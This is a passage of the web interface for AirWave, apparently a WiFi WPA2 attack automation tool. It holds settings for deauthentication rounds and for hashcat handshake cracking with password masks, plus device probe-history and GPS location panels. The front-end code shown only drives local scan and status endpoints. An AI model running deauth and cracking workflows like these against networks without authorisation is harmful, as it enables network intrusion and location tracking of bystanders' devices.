        <button id="lib-dev-un" class="btn btn-sm btn-primary" onclick="setLibDeviceFilter('unassociated')">只看未关联</button>
        <button id="lib-dev-all" class="btn btn-sm btn-ghost" onclick="setLibDeviceFilter('all')">显示全部设备</button>
        <span style="font-size:11px;color:var(--text3);">点击 MAC 或「档案」查看当前连接与 Probe 历史</span>
      </div>
      <div class="detail-note warn" style="margin-bottom:10px;">
        Probe 历史里的 SSID 是设备主动寻找过的网络，<b>不代表当前连接</b>；当前连接状态单独标在每台设备上。
      </div>
      <div id="lib-device-list"></div>
    </div>
  </div>

  <!-- 配置面板 -->
  <div id="panel-config" class="panel">
    <div class="card">
      <div class="card-title">Windows 计算节点配置</div>
      <div class="form-grid">
        <div class="form-group">
          <label>Windows IP / 主机名</label>
          <input id="cfg-host" placeholder="192.168.1.100">
        </div>
        <div class="form-group">
          <label>SSH 端口</label>
          <input id="cfg-port" type="number" value="22">
        </div>
        <div class="form-group">
          <label>备用主机（公网 DNAT 兜底，可留空）</label>
          <input id="cfg-host-alt" placeholder="ftp.example.com">
        </div>
        <div class="form-group">
          <label>备用端口</label>
          <input id="cfg-port-alt" type="number" value="6666">
        </div>
        <div class="form-group">
          <label>Windows 用户名</label>
          <input id="cfg-user" placeholder="Administrator">
        </div>
        <div class="form-group">
          <label>Windows 密码（留空则用免密登录）</label>
          <input id="cfg-password" type="password" placeholder="密码">
        </div>
        <div class="form-group">
          <label>Hashcat 路径</label>
          <input id="cfg-hashcat" placeholder="C:\hashcat-6.2.6\hashcat.exe">
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">攻击参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>扫描时长（秒）</label>
          <input id="cfg-scan" type="number" value="20">
        </div>
        <div class="form-row">
          <label>实时刷新间隔（秒）</label>
          <input id="cfg-refresh" type="number" value="2" min="1" max="10">
        </div>
        <div class="form-row">
          <label>持续扫描（不自动停止）</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;">
            <input type="checkbox" id="cfg-continuous" style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">开启后扫描持续运行，手动停止</span>
          </label>
        </div>
        <div class="form-group">
          <label>Deauth 轮数</label>
          <input id="cfg-rounds" type="number" value="3">
        </div>
        <div class="form-group">
          <label>每轮 Deauth 帧数</label>
          <input id="cfg-frames" type="number" value="10">
        </div>
        <div class="form-group">
          <label>每轮等待时间（秒）</label>
          <input id="cfg-wait" type="number" value="18">
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">Hashcat 参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>哈希模式</label>
          <input id="cfg-mode" value="22000">
        </div>
        <div class="form-group">
          <label>掩码预设</label>
          <select id="cfg-mask-preset" onchange="applyMaskPreset()">
            <option value="">自定义</option>
            <option value="?d?d?d?d?d?d?d?d">8位纯数字</option>
            <option value="?l?l?l?l?l?l?l?l">8位小写字母</option>
            <option value="?l?l?l?l?l?l?l?d">8位小写+数字</option>
            <option value="?u?l?l?l?l?l?l?d">8位首大写+小写+数字</option>
            <option value="?h?h?h?h?h?h?h?h">8位十六进制</option>
            <option value="1?d?d?d?d?d?d?d?d?d?d">手机号 11 位</option>
          </select>
        </div>
        <div class="form-group">
          <label>掩码</label>
          <input id="cfg-mask" value="?d?d?d?d?d?d?d?d">
        </div>
        <div class="form-group">
          <label>负载类型 (-w)</label>
          <select id="cfg-workload">
            <option value="1">1 低</option>
            <option value="2">2 经济</option>
            <option value="3">3 默认</option>
            <option value="4">4 极限</option>
          </select>
        </div>
        <div class="form-group">
          <label>设备类型 (-D)</label>
          <select id="cfg-device">
            <option value="1">1 CPU</option>
            <option value="2">2 GPU (CUDA)</option>
            <option value="3">3 GPU (OpenCL)</option>
            <option value="0">0 自动</option>
          </select>
        </div>
        <div class="form-group">
          <label>字典目录（留空则用 hashcat 同级 wordlists）</label>
          <input id="cfg-wordlist" placeholder="C:\...\hashcat-6.2.6\wordlists">
        </div>
        <div class="form-group">
          <label>--force</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;padding-top:6px;">
            <input type="checkbox" id="cfg-force" style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">SSH 非交互会话下忽略告警</span>
          </label>
        </div>
      </div>
      <div style="margin-top:16px; display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
        <button class="btn btn-primary" onclick="saveConfig()">保存配置</button>
        <button id="test-btn" class="btn btn-ghost" onclick="testWorker()">测试连接</button>
        <span id="cfg-saved" style="color:var(--green); font-size:13px; display:none;">已保存 ✓</span>
      </div>
      <div id="test-result" style="margin-top:16px; display:none;">
        <div id="test-status" class="status-box"></div>
        <div id="test-steps" style="margin-top:12px;"></div>
      </div>
    </div>
  </div>

  <!-- 关于面板 -->
  <div id="panel-about" class="panel">
    <div class="card">
      <div class="card-title"><span>关于 AirWave</span></div>
      <div style="font-size:14px; line-height:2.2;">
        <div>版本：<span style="color:var(--accent); font-family:var(--font-code);">v0.7.2</span></div>
        <div>邮箱：<a href="mailto:806414615@qq.com" style="color:var(--accent); text-decoration:none;">806414615@qq.com</a></div>
        <div>网站：<a href="https://github.com/proapgandistic/AirWave" target="_blank" style="color:var(--accent); text-decoration:none;">https://github.com/proapgandistic/AirWave</a></div>
        <div>相关项目：<a href="https://github.com/proapgandistic/PiSubGhz" target="_blank" style="color:var(--accent); text-decoration:none;">PiSubGhz</a>（树莓派 Sub-GHz 工具）</div>
      </div>
      <div style="margin-top:18px; padding-top:14px; border-top:1px solid var(--border); color:var(--text2); font-size:12px; line-height:1.9;">
        WiFi WPA2 安全测试自动化工具<br>
        Kali 树莓派抓包 + Windows GPU 破解<br>
        仅供学习与授权测试使用
      </div>
    </div>
  </div>

</div>

<div id="device-modal" class="modal-overlay" onclick="closeDeviceModal(event)">
  <div class="modal-card" onclick="event.stopPropagation()">
    <div class="modal-head">
      <div>
        <div class="modal-title">设备档案</div>
        <div id="device-modal-sub" style="font-size:11px;color:var(--text3);margin-top:3px;"></div>
      </div>
      <button class="modal-close" onclick="closeDeviceModal()" aria-label="关闭">×</button>
    </div>
    <div id="device-modal-body"></div>
  </div>
</div>

<div class="footer">AirWave v0.7.2 · 仅供学习与授权测试使用</div>

<script>
let currentTarget = null;
let scanPoller = null;
let scanStartedAtFloor = 0;
let sortField = 'power';
let sortDir = 'desc';
let openDetailBssid = null;
let lastSortedBssids = [];
let apFilter = 'all';
let lastScanAps = [];
let attackPoller = null;
let probePoller = null;

function switchTab(name) {
  document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
  event.target.classList.add('active');
  document.getElementById('panel-' + name).classList.add('active');
  if (name === 'known') loadKnown();
  if (name === 'library') loadLibrary();
  if (name === 'assets') loadAssets();
  if (name === 'gps') refreshGps();
  if (name === 'lab') loadLab();
  if (name === 'scan') resumeScanIfRunning();
  if (name === 'lab' || name === 'scan') refreshRadar();
  if (name === 'config') loadConfig();
}

// ---- GPS / 定位来源状态 ----
function gpsEsc(v) {
  return String(v === null || v === undefined ? '' : v)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;').replace(/'/g, '&#39;');
}

function gpsAge(sec) {
  if (sec === null || sec === undefined || Number.isNaN(Number(sec))) return '无时间';
  const s = Math.max(0, Math.floor(Number(sec)));
  if (s < 60) return s + ' 秒前';
  if (s < 3600) return Math.floor(s / 60) + ' 分 ' + (s % 60) + ' 秒前';
  return Math.floor(s / 3600) + ' 小时 ' + Math.floor((s % 3600) / 60) + ' 分前';
}

function gpsDotColor(status) {
  return ({
    active_live: '#22c55e',
    active_holding: '#f59e0b',
    active_stale: '#f97316',
    standby: '#38bdf8',
    stale: '#f59e0b',
    waiting_location: '#facc15',
    offline: '#64748b',
    never: '#475569'
  })[status] || '#64748b';
}

function gpsCoord(lat, lon) {
  if (lat === null || lat === undefined || lon === null || lon === undefined) return '等待有效坐标';
  return Number(lat).toFixed(6) + '°, ' + Number(lon).toFixed(6) + '°';
}

function gpsShortId(id) {
  id = String(id || '');
  return id.length > 13 ? id.slice(0, 8) + '…' : id;
}

function gpsEventText(e) {
  if (e.kind === 'location') {
    return '<b>' + gpsEsc(e.source) + '</b> 坐标 ' + gpsCoord(e.lat, e.lon) +
      '，精度 ' + (e.accuracy === null || e.accuracy === undefined ? '—' : Math.round(e.accuracy) + 'm') +
      (e.trigger ? '，触发 <code>' + gpsEsc(e.trigger) + '</code>' : '') +
      (e.monitoring_mode !== null && e.monitoring_mode !== undefined && e.monitoring_mode !== '' ? '，模式 m=' + gpsEsc(e.monitoring_mode) : '') +
      (e.active_source ? '；选用 <b>' + gpsEsc(e.active_source) + '</b>' : '');
  }
  if (e.kind === 'ignored_protocol_message') {
    return '<b>' + gpsEsc(e.protocol || 'owntracks') + '</b> 协议消息 <code>' + gpsEsc(e.msg_type || '') + '</code> 已确认，不需要坐标。';
  }
  if (e.kind === 'unaccepted_owntracks_message') {
    return '<span style="color:#fbbf24;">未识别消息</span> <code>' + gpsEsc(e.msg_type || '') + '</code>：' + gpsEsc(e.error || '');
  }
  return gpsEsc(e.kind || 'event');
}

async function refreshGpsEvents() {
  const box = document.getElementById('gps-events');
  if (!box) return;
  try {
    const d = await (await fetch('/api/location/events?limit=18', {cache: 'no-store'})).json();
    const events = d.events || [];
    if (!events.length) {
      box.innerHTML = '<div class="empty-state" style="padding:18px;">暂无 iPhone/通用来源事件；Android 周期坐标不写入此流。</div>';
      return;
    }
    box.innerHTML = events.map(e => {
      const color = e.kind === 'location' ? '#22c55e' :
        (e.kind === 'unaccepted_owntracks_message' ? '#f59e0b' : '#38bdf8');
      return '<div style="display:grid;grid-template-columns:145px 1fr;gap:10px;padding:9px 10px;border:1px solid var(--border);border-radius:8px;background:var(--bg3);">' +
        '<span style="font-family:var(--font-code);font-size:11px;color:var(--text3);">' + gpsEsc(e.at || '') + '</span>' +
        '<span style="font-size:12px;line-height:1.65;color:var(--text2);"><i style="display:inline-block;width:7px;height:7px;border-radius:50%;background:' + color + ';margin-right:7px;"></i>' +
        gpsEventText(e) + (e.remote ? ' <span style="color:var(--text3);">· ' + gpsEsc(e.remote) + '</span>' : '') + '</span></div>';
    }).join('');
  } catch (err) {
    box.innerHTML = '<div class="empty-state">事件读取失败：' + gpsEsc(err) + '</div>';
  }
}

async function refreshGps() {
  const grid = document.getElementById('gps-source-grid');
  if (!grid) return;
  let d;
  try {
    d = await (await fetch('/api/location', {cache: 'no-store'})).json();
  } catch (err) {
    const dot = document.getElementById('gps-active-dot');
    if (dot) dot.style.background = '#ef4444';
    const src = document.getElementById('gps-active-source');
    if (src) src.textContent = '定位接口不可用';
    const coords = document.getElementById('gps-active-coords');
    if (coords) coords.textContent = String(err);
    return;
  }

  const sources = d.sources || [];
  const activeView = sources.find(s => s.active) || null;
  const active = (d.active && (d.active.lat !== null && d.active.lat !== undefined))
    ? d.active
    : ((d.lat !== null && d.lat !== undefined) ? d : (activeView || {}));
  const dotColor = activeView ? gpsDotColor(activeView.status) : '#475569';

  const dot = document.getElementById('gps-active-dot');
  dot.style.background = dotColor;
  dot.style.boxShadow = '0 0 0 4px ' + dotColor + '22, 0 0 14px ' + dotColor + '88';
  document.getElementById('gps-active-source').textContent =
    active.lat !== null && active.lat !== undefined ?
      (activeView ? activeView.label : (d.active_source || active.source || '当前坐标')) : '等待坐标';
  document.getElementById('gps-active-badge').textContent = activeView ? activeView.status_text : 'NO FIX';
  document.getElementById('gps-active-badge').style.color = dotColor;
  document.getElementById('gps-active-badge').style.background = dotColor + '22';
  document.getElementById('gps-active-coords').textContent = gpsCoord(active.lat, active.lon);

  const meta = [];
  if (active.accuracy !== null && active.accuracy !== undefined) meta.push('精度 ±' + Math.round(active.accuracy) + 'm');
  if (active.alt !== null && active.alt !== undefined) meta.push('高度 ' + Math.round(active.alt) + 'm');
  if (active.updated_at) meta.push('坐标时间 ' + active.updated_at);
  if (activeView && activeView.age_sec !== null) meta.push(gpsAge(activeView.age_sec));
  if (activeView && activeView.remote) meta.push('IP ' + activeView.remote);
  document.getElementById('gps-active-meta').innerHTML = meta.length ? meta.map(gpsEsc).join(' · ') : '尚未收到有效坐标';

  const fallbackMin = Math.round((d.fallback_sec || 900) / 60);
  document.getElementById('gps-priority').innerHTML = [
    ['1', 'iPhone / OwnTracks', 100],
    ['2', 'Android / GPSLogger', 50],
    ['3', '其他通用来源', 10]
  ].map(([n, name]) =>
    '<div style="display:flex;align-items:center;gap:9px;"><span style="width:20px;height:20px;border-radius:50%;background:rgba(34,211,238,0.16);color:#22d3ee;display:inline-flex;align-items:center;justify-content:center;font-size:11px;font-weight:700;">' + n + '</span><span>' + name + '</span></div>'
  ).join('') + '<div style="color:var(--text3);font-size:12px;line-height:1.7;">iPhone 有有效坐标时优先采用；超过 ' + fallbackMin + ' 分钟未更新且 Android 仍新鲜时，临时使用 Android，iPhone 恢复后自动切回。</div>';

  let reason = '当前按来源优先级自动选择。';
  if (d.selection_reason === 'fresh_fallback') reason = 'iPhone 坐标已超过跌落阈值，当前临时采用新鲜的 Android 坐标；iPhone 恢复上报后会自动切回。';
  if (d.selection_reason === 'stale_last_known') reason = '所有来源都超过新鲜阈值，当前保留优先级最高的最后已知坐标用于扫描标记。';
  if (d.selection_reason === 'locked') reason = '当前为手动锁定来源；即使坐标超过自动跌落时间，也继续使用该来源最后已知位置。切回自动后恢复 iPhone 优先策略。';
  if (d.selection_reason === 'no_location') reason = '还没有任何手机上报有效坐标。';
  document.getElementById('gps-reason').textContent = reason;

  const mode = d.selection_mode || 'priority';
  const hasIphone = sources.some(s => s.key === 'owntracks' && s.lat !== null);
  const hasAndroid = sources.some(s => s.key === 'gpslogger' && s.lat !== null);
  const modeDefs = [
    {key: 'priority', label: '自动：iPhone 优先', color: '#22d3ee', disabled: false},
    {key: 'lock:owntracks', label: '锁定 iPhone', color: '#22c55e', disabled: !hasIphone},
    {key: 'lock:gpslogger', label: '锁定 Android', color: '#38bdf8', disabled: !hasAndroid}
  ];
  document.getElementById('gps-mode-buttons').innerHTML = modeDefs.map(m => {
    const selected = mode === m.key;
    const bg = selected ? m.color : 'var(--bg2)';
    const fg = selected ? '#06121a' : 'var(--text2)';
    return '<button class="btn btn-sm" ' + (m.disabled ? 'disabled title="该来源尚无有效坐标"' : '') +
      ' onclick="setGpsMode(\'' + m.key + '\')" style="border:1px solid ' + (selected ? m.color : 'var(--border)') +
      ';background:' + bg + ';color:' + fg + ';font-weight:' + (selected ? '700' : '500') + ';">' + m.label + '</button>';
  }).join('');

  grid.innerHTML = sources.map(s => {
    const color = gpsDotColor(s.status);
    const border = s.active ? '1px solid ' + color + '88;box-shadow:0 0 0 1px ' + color + '22 inset;' : '1px solid var(--border);';
    const rows = [];
    if (s.lat !== null && s.lat !== undefined) {
      rows.push('<div style="font-family:var(--font-code);font-size:13px;color:var(--text);">' + gpsCoord(s.lat, s.lon) + '</div>');
      const parts = [];
      if (s.accuracy !== null && s.accuracy !== undefined) parts.push('±' + Math.round(s.accuracy) + 'm');
      if (s.alt !== null && s.alt !== undefined) parts.push('高度 ' + Math.round(s.alt) + 'm');
      if (s.age_sec !== null) parts.push(gpsAge(s.age_sec));
      if (parts.length) rows.push('<div>' + parts.map(gpsEsc).join(' · ') + '</div>');
    } else {
      rows.push('<div style="color:var(--text3);">暂无坐标</div>');
    }
    const foot = [];
    if (s.last_seen_at) foot.push('消息 ' + s.last_seen_at);
    if (s.count) foot.push('坐标包 ' + s.count);
    if (s.remote) foot.push(s.remote);
    if (s.tracker_id) foot.push('tid ' + gpsShortId(s.tracker_id));
    if (s.device_id) foot.push('dev ' + gpsShortId(s.device_id));
    if (s.last_msg_type) foot.push('type=' + s.last_msg_type);
    if (s.last_trigger) foot.push('t=' + s.last_trigger);
    if (s.monitoring_mode !== '' && s.monitoring_mode !== null && s.monitoring_mode !== undefined) foot.push('m=' + s.monitoring_mode);
    return '<div style="' + border + 'border-radius:12px;padding:14px;background:var(--bg3);">' +
      '<div style="display:flex;align-items:center;gap:9px;margin-bottom:10px;">' +
      '<span style="width:11px;height:11px;border-radius:50%;background:' + color + ';box-shadow:0 0 0 4px ' + color + '1f;"></span>' +
      '<b style="font-size:14px;">' + gpsEsc(s.label) + '</b>' +
      (s.active ? '<span class="badge" style="margin-left:auto;background:' + color + '22;color:' + color + ';">采用中</span>' :
        '<span class="badge" style="margin-left:auto;background:rgba(148,163,184,0.14);color:var(--text2);">' + gpsEsc(s.status_text) + '</span>') +
      '</div>' +
      '<div style="display:flex;flex-direction:column;gap:6px;font-size:12px;color:var(--text2);line-height:1.6;">' +
      rows.join('') +
      (foot.length ? '<div style="color:var(--text3);font-size:11px;word-break:break-all;">' + foot.map(gpsEsc).join(' · ') + '</div>' : '') +
      '</div></div>';
  }).join('');

  const ep = document.getElementById('gps-endpoint');
  if (ep) ep.textContent = window.location.origin + '/api/location';
  const ingestOn = d.direct_ingest_enabled !== false;
  const toggle = document.getElementById('direct-ingest-toggle');
  const ingestLabel = document.getElementById('direct-ingest-label');
  const endpointBox = document.getElementById('gps-endpoint-box');
  const ingestMsg = document.getElementById('direct-ingest-msg');
  if (toggle && document.activeElement !== toggle) toggle.checked = ingestOn;
  if (ingestLabel) {
    ingestLabel.textContent = ingestOn ? '开启' : '关闭';
    ingestLabel.style.color = ingestOn ? '#22c55e' : '#f59e0b';
  }
  if (endpointBox) endpointBox.style.opacity = ingestOn ? '1' : '.45';
  if (ingestMsg) {
    ingestMsg.textContent = ingestOn
      ? '设备可直接填写上方局域网地址；在线报文由 Pi 转发 FTW。'
      : '直报已关闭：Pi 不接收手机 POST，仅展示从 FTW 拉取的中心状态。';
    ingestMsg.style.color = ingestOn ? 'var(--text3)' : '#f59e0b';
  }
  refreshGpsEvents();
  refreshEdgeSync();
}

function edgeDot(id, state, ok) {
  const el = document.getElementById(id);
  if (!el) return;
  let color = 'var(--text3)';
  if (state === 'disabled') color = '#475569';
  else if (ok === true || state === 'ok') color = '#22c55e';
  else if (state === 'error' || ok === false) color = '#ef4444';
  el.style.background = color;
  el.style.boxShadow = '0 0 0 4px ' + color + '22';
}

function edgeFmtTs(ts) {
  if (!ts) return '—';
  try { return new Date(ts * 1000).toLocaleString('zh-CN', {hour12:false}); } catch (_) { return '—'; }
}

function edgeSetLink(id, url) {
  const a = document.getElementById(id);
  if (!a) return;
  if (url) {
    a.href = url;
    a.style.pointerEvents = 'auto';
    a.style.opacity = '1';
  } else {
    a.removeAttribute('href');
    a.style.pointerEvents = 'none';
    a.style.opacity = '.45';
  }
}

async function refreshEdgeSync() {
  try {
    const s = await (await fetch('/api/edge-sync', {cache:'no-store'})).json();
    const lan = s.lan || {};
    const wan = s.wan || {};
    edgeDot('edge-lan-dot', lan.state, lan.ok);
    edgeDot('edge-wan-dot', wan.state, wan.ok);

    const successFresh = s.last_success_ts && (!s.last_error_ts || s.last_success_ts >= s.last_error_ts);
    const syncState = !s.running && s.agent_state === 'not_installed' ? '未安装' :
      (s.last_error && !successFresh ? '异常/重试中' : (s.last_success_ts ? '已同步' : '启动中'));
    edgeDot('edge-sync-dot', successFresh ? 'ok' : (s.last_error ? 'error' : 'unknown'), successFresh);
    const text = document.getElementById('edge-sync-text');
    if (text) text.textContent = syncState;

    const meta = document.getElementById('edge-sync-meta');
    if (meta) {
      const rows = [
        'GPS 游标 ' + (s.gps_cursor ?? 0) + (s.gps_max_id ? ' / ' + s.gps_max_id : ''),
        '待传 GPS ' + (s.gps_pending ?? '—'),
        '待传扫描 ' + (s.scans_pending ?? '—'),
        '最后成功 ' + edgeFmtTs(s.last_success_ts),
        s.active_endpoint ? '活动链路 ' + s.active_endpoint : '',
        s.last_error ? '<span style="color:#fbbf24;">' + gpsEsc(s.last_error) + '</span>' : ''
      ].filter(Boolean);
      meta.innerHTML = rows.join(' · ');
    }
    edgeSetLink('edge-lan-link', s.center_lan_url);
    edgeSetLink('edge-wan-link', s.center_wan_url);
  } catch (err) {
    const meta = document.getElementById('edge-sync-meta');
    if (meta) meta.textContent = '同步状态读取失败：' + err;
  }
}

async function setGpsMode(mode) {
  try {
    const resp = await fetch('/api/location/selection', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({mode})
    });
    if (!resp.ok) {
      let detail = '切换失败';
      try { detail = (await resp.json()).detail || detail; } catch (_) {}
      const reason = document.getElementById('gps-reason');
      if (reason) reason.textContent = detail;
    }
  } catch (err) {
    const reason = document.getElementById('gps-reason');
    if (reason) reason.textContent = '切换选择模式失败：' + err;
  }
  refreshGps();
}

async function setDirectIngest(enabled) {
  const toggle = document.getElementById('direct-ingest-toggle');
  const msg = document.getElementById('direct-ingest-msg');
  if (toggle) toggle.disabled = true;
  if (msg) {
    msg.textContent = enabled ? '正在开启 Pi 局域网上报入口…' : '正在关闭 Pi 局域网上报入口…';
    msg.style.color = 'var(--text3)';
  }
  try {
    const resp = await fetch('/api/location/ingest-settings', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({enabled: !!enabled})
    });
    if (!resp.ok) {
      let detail = '设置失败';
      try { detail = (await resp.json()).detail || detail; } catch (_) {}
      throw new Error(detail);
    }
    await refreshGps();
  } catch (err) {
    if (msg) {
      msg.textContent = '切换失败：' + err.message;
      msg.style.color = '#ef4444';
    }
    if (toggle) toggle.checked = !enabled;
  } finally {
    if (toggle) toggle.disabled = false;
  }
}

setInterval(() => {
  if (document.getElementById('panel-gps')?.classList.contains('active')) refreshGps();
}, 3000);

// ---- 扫描 ----
let isScanning = false;
let scanContinuous = false;
let scanStopping = false;

async function toggleScan() {
  if (scanStopping) {
    toast('上一次扫描正在做最终保存，请稍等', 'warn');
    return;
  }
  if (isScanning) {
    await stopScan();
  } else {
    await startScan(false);
  }
}

async function continueScan() {
  // 已经在持续扫描时，点“继续扫描”不应该重启一轮把列表重建
  if (isScanning && scanContinuous) {
    document.getElementById('scan-info').textContent = '持续扫描已经在运行，点“停止扫描”才会结束并做最终保存';
    return;
  }

  // 上一次刚点过停止，等最终保存落盘后再开新的一轮，避免两个 airodump 抢网卡
  if (scanStopping) {
    document.getElementById('scan-info').textContent = '等待上一次扫描做最终保存...';
    for (let i = 0; i < 30; i++) {
      await new Promise(r => setTimeout(r, 1000));
      try {
        const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
        if (d.status !== 'scanning' && d.status !== 'stopped') {
          scanStopping = false;
          scanStartedAtFloor = d.started_at_ts || 0;
          break;
        }
      } catch (e) {}
    }
    if (scanStopping) {
      toast('上一次扫描仍在收尾，请稍后再继续', 'warn');
      return;
    }
  }

  if (isScanning) {
    await stopScan();
    // 等上一轮真正退出，避免两个 airodump 抢同一块网卡
    for (let i = 0; i < 30; i++) {
      await new Promise(r => setTimeout(r, 1000));
      const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
      if (d.status !== 'scanning' && d.status !== 'stopped') {
        scanStartedAtFloor = d.started_at_ts || 0;
        break;
      }
    }
    scanStopping = false;
  }
  await startScan(true);
}

function setScanBand(label, detail) {
  const el = document.getElementById('scan-band');
  if (!el) return;
  el.textContent = label || 'SCAN IDLE';
  el.title = detail || '';
}

let currentRegdomain = '';

function setRegButtonDisabled(disabled) {
  const btn = document.getElementById('reg-btn');
  if (btn) btn.disabled = !!disabled;
}

async function refreshRegdomain() {
  const btn = document.getElementById('reg-btn');
  const label = document.getElementById('reg-label');
  try {
    const d = await (await fetch('/api/regdomain', {cache: 'no-store'})).json();
    currentRegdomain = d.country || '';
    const b = d.bands || {};
    if (btn) {
      btn.textContent = 'REG ' + (currentRegdomain || '?');
      btn.title = '当前 ' + (currentRegdomain || '未知') +
        ' · 2.4G ' + (b.bg || '?') + ' · 5G ' + (b.a || '?') +
        '；点击切换 US / CN';
    }
    if (label) {
      label.textContent = '当前频域：' + (currentRegdomain || 'UNKNOWN');
      label.title = '2.4G ' + (b.bg || '?') + ' · 5G ' + (b.a || '?') +
        '；点击右侧 REG 按钮切换';
      label.style.color = currentRegdomain === 'CN' ? '#4ade80' : '#c084fc';
    }
  } catch (e) {
    if (btn) { btn.textContent = 'REG ?'; btn.title = '读取 regulatory 失败'; }
    if (label) { label.textContent = '当前频域：UNKNOWN'; label.title = '读取 regulatory 失败'; }
  }
}

async function refreshRadar() {
  const badge = document.getElementById('radar-label');
  const lab = document.getElementById('radar-lab');
  try {
    const d = await (await fetch('/api/radar/status', {cache: 'no-store'})).json();
    let text = 'RADAR: --';
    let color = '#fbbf24';
    let detail = '';
    if (!d.ok) {
      text = 'RADAR: 读取失败';
      color = '#f87171';
      detail = d.error || '无法读取 wiphy / dmesg';
    } else if (d.triggered) {
      text = 'RADAR: 事件 ' + d.events.length;
      color = '#f87171';
      detail = '最近雷达事件：\n' + d.events.join('\n');
    } else if (!d.supported) {
      text = 'RADAR: 不支持';
      color = '#94a3b8';
      detail = d.monitor + ' / ' + (d.phy || '?') + ' 未上报 radar detection 信道';
    } else {
      text = 'RADAR: 支持 · ' + d.count + ' DFS';
      if (d.current_is_dfs) text += ' · 当前 CH' + d.current_channel + ' DFS';
      detail = d.monitor + ' / ' + d.phy + ' 支持 ' + d.count + ' 个 radar detection 信道\n' +
        d.channels.join(', ') + '\n当前信道：' + (d.current_channel == null ? '未知' : 'CH' + d.current_channel) +
        (d.current_is_dfs ? '（DFS）' : '（非 DFS）') + '\n最近雷达事件：未发现';
    }
    if (badge) {
      badge.textContent = text;
      badge.style.color = color;
      badge.title = detail;
    }
    if (lab) {
      lab.innerHTML = '<b style="color:' + color + ';">' + escapeHtml(text) + '</b>' +
        '<br><span style="color:var(--text3);">' + escapeHtml(detail).replace(/\n/g, '<br>') + '</span>';
    }
  } catch (e) {
    if (badge) { badge.textContent = 'RADAR: 读取失败'; badge.style.color = '#f87171'; badge.title = String(e); }
    if (lab) { lab.textContent = '雷达检测：读取失败 · ' + e; }
  }
}

async function toggleRegdomain() {
  if (isScanning) {
    document.getElementById('scan-info').textContent = '扫描进行中，先停止扫描再切 regulatory';
    return;
  }
  const target = currentRegdomain === 'CN' ? 'US' : 'CN';
  setRegButtonDisabled(true);
  try {
    const resp = await fetch('/api/regdomain', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({country: target})
    });
    const d = await resp.json().catch(() => ({}));
    if (!resp.ok || !d.ok) {
      document.getElementById('scan-info').textContent =
        '切换 ' + target + ' 失败：' + (d.error || ('HTTP ' + resp.status));
      await refreshRegdomain();
      return;
    }
    await refreshRegdomain();
    await refreshRadar();
    document.getElementById('scan-info').textContent =
      'Regulatory 已切到 ' + (d.country || target) +
      ' · 2.4G ' + (d.bands?.bg || '') + ' · 5G ' + (d.bands?.a || '');
  } catch (e) {
    document.getElementById('scan-info').textContent = '切换 regulatory 失败：' + e;
  } finally {
    setRegButtonDisabled(false);
  }
}

async function startScan(continuous) {
  isScanning = true;
  scanStopping = false;
  scanContinuous = continuous;
  const btn = document.getElementById('scan-btn');
  const cont = document.getElementById('scan-cont-btn');
  btn.disabled = false;
  btn.textContent = '停止扫描';
  btn.className = 'btn btn-danger';
  cont.disabled = true;
  setRegButtonDisabled(true);
  setScanBand('SCAN STARTING', '正在启动 airodump-ng');
  document.getElementById('scan-info').textContent = continuous ? '持续扫描中（不停），每 15 秒自动保存；点「停止扫描」做最终保存' : '扫描一次，完成后自动写入资源库';
  document.getElementById('scan-status').className = 'status-box status-running';
  document.getElementById('scan-status').innerHTML = '<span class="spinner"></span> ' + (continuous ? '正在继续扫描（保留已有结果，每 15 秒自动保存）...' : '正在扫描周围 WiFi...');
  if (!continuous) {
    document.getElementById('ap-list').innerHTML = '';
    document.getElementById('unassoc-list').innerHTML = '<div class="empty-state" style="padding:24px;"><div>正在扫描...</div></div>';
    document.getElementById('unassoc-count').textContent = '0 台';
  }
  const dur = parseInt(document.getElementById('cfg-scan')?.value) || 45;
  try {
    const prev = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
    scanStartedAtFloor = prev.started_at || 0;
  } catch (e) { scanStartedAtFloor = 0; }
  const resp = await fetch('/api/scan/start', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({continuous: continuous ? true : false, duration: continuous ? 0 : dur})
  });
  const startData = await resp.json().catch(() => ({}));
  if (startData.scan_id) {
    document.getElementById('scan-status').innerHTML = '<span class="spinner"></span> 扫描 #' + startData.scan_id + ' 已启动，每 15 秒自动保存...';
  }
  if (scanPoller) clearInterval(scanPoller);
  scanPoller = setInterval(pollScan, 1000);
}

async function stopScan() {
  await fetch('/api/scan/stop', {method: 'POST'});
  isScanning = false;
  scanContinuous = false;
  scanStopping = true;
  const btn = document.getElementById('scan-btn');
  const cont = document.getElementById('scan-cont-btn');
  btn.disabled = false;
  btn.textContent = '扫描一次（45 秒）';
  btn.className = 'btn btn-primary';
  cont.disabled = false;
  setRegButtonDisabled(false);
  document.getElementById('scan-info').textContent = '已停止，正在做最终保存并写入资源库...';
  setScanBand('SCAN STOPPING', '等待 airodump-ng 收尾并写最终文件');
}

// ---- 主动 Probe ----
function toggleProbeSwitch() {
  const t = document.getElementById('probe-toggle');
  if (!t) return;
  if (t.checked) {
    startActiveProbe();
  } else if (probePoller) {
    // 只是关掉开关，不中断已经在跑的这一轮；结果仍会显示
  }
}

async function startActiveProbe() {
  if (isScanning) {
    toast('先停止扫描，再做主动 Probe（同一块网卡不能同时跳频抓包和发射）', 'warn');
    const t = document.getElementById('probe-toggle');
    if (t) t.checked = false;
    return;
  }
  const input = document.getElementById('probe-ssid');
  const ssids = (input.value || '').split(/[,，]/).map(s => s.trim()).filter(Boolean).slice(0, 8);
